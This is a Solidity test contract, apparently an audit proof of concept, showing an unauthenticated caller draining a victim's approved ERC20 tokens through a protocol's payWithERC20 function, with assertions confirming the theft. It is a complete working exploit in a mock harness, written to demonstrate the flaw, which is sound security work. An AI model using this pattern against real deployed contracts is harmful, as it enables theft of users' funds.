// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_260_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        // Admin enables the payment token as normal protocol setup.
        blueprint.addPaymentAddress(address(mockToken));

        // Victim funds wallet and gives the protocol a standing max approval.
        mockToken.mint(victim, 1_000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Unauthenticated attacker drains the victim's approved tokens directly.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 500e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), attackerBefore + 500e18, "attacker did not receive drained funds");
        assertEq(mockToken.balanceOf(victim), victimBefore - 500e18, "victim was not drained");
    }
}
